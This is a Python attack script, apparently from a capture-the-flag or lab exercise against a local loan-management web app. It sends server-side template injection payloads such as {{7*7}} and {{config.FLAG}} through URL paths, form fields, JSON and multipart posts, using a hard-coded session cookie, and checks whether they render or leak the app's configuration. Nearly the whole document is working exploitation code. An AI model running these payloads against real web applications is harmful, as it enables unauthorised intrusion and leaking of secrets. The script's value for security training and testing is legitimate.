import requests

TARGET = "http://127.0.0.1:32789"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

# Test URL path injection on various endpoints
paths = [
    "/profile/{{7*7}}",
    "/profile/%7B%7B7*7%7D%7D",
    "/home/{{7*7}}",
    "/home/%7B%7B7*7%7D%7D",
    "/{{7*7}}",
    "/%7B%7B7*7%7D%7D",
    "/loan_details/{{7*7}}",
    "/amortization/{{7*7}}",
    "/profile/{{config.FLAG}}",
    "/profile/%7B%7Bconfig.FLAG%7D%7D",
]

print("[*] Testing URL path SSTI injection...")
for path in paths:
    try:
        url = TARGET + path
        r = requests.get(url, cookies=COOKIE, allow_redirects=False, timeout=10)
        has_49 = "49" in r.text and "{{" not in r.text and "{%" not in r.text
        snippet = ""
        if has_49:
            snippet = "[!!!] SSTI RENDER IN PATH!"
        elif r.status_code == 302:
            loc = r.headers.get('Location', '')
            snippet = f"302 -> {loc}"
        else:
            snippet = r.text[:80].replace('\n', ' ').strip()
        print(f"  {path:<45} -> {r.status_code} len={len(r.text):<6} has49={has_49} | {snippet}")
    except Exception as e:
        print(f"  {path:<45} -> ERROR: {e}")

# Also test if /profile/<value> sets the name field and renders on /home
print("\n[*] Testing if /profile/<value> sets name and renders on /home...")
test_vals = ["John", "{{7*7}}", "{{config.FLAG}}"]
for val in test_vals:
    try:
        # Try GET /profile/<val>
        r1 = requests.get(f"{TARGET}/profile/{val}", cookies=COOKIE, allow_redirects=False, timeout=10)
        if r1.status_code == 302:
            r2 = requests.get(f"{TARGET}/home", cookies=COOKIE, timeout=10)
            import re
            m = re.search(r'Welcome\s+(.+?)\s+Doe', r2.text)
            echoed = m.group(1) if m else "NO_MATCH"
            print(f"  GET /profile/{val:<20} -> 302, /home echo='{echoed}'")
        else:
            print(f"  GET /profile/{val:<20} -> {r1.status_code} len={len(r1.text)}")
    except Exception as e:
        print(f"  GET /profile/{val:<20} -> ERROR: {e}")

# Test POST to /profile with URL-encoded path parameter
print("\n[*] Testing Content-Type variations on POST /profile...")
import json
base_data = {
    "name": "John",
    "lastname": "Doe", 
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

# JSON content type
json_data = base_data.copy()
json_data["name"] = "{{7*7}}"
try:
    r = requests.post(f"{TARGET}/profile", json=json_data, cookies=COOKIE, allow_redirects=False, timeout=10)
    print(f"  POST JSON name={{7*7}} -> {r.status_code} len={len(r.text)}")
except Exception as e:
    print(f"  POST JSON -> ERROR: {e}")

# Multipart form data
try:
    r = requests.post(f"{TARGET}/profile", files={"name": (None, "{{7*7}}")}, data={k:v for k,v in base_data.items() if k != "name"}, cookies=COOKIE, allow_redirects=False, timeout=10)
    print(f"  POST multipart name={{7*7}} -> {r.status_code} len={len(r.text)}")
except Exception as e:
    print(f"  POST multipart -> ERROR: {e}")

print("\n[*] Done.")
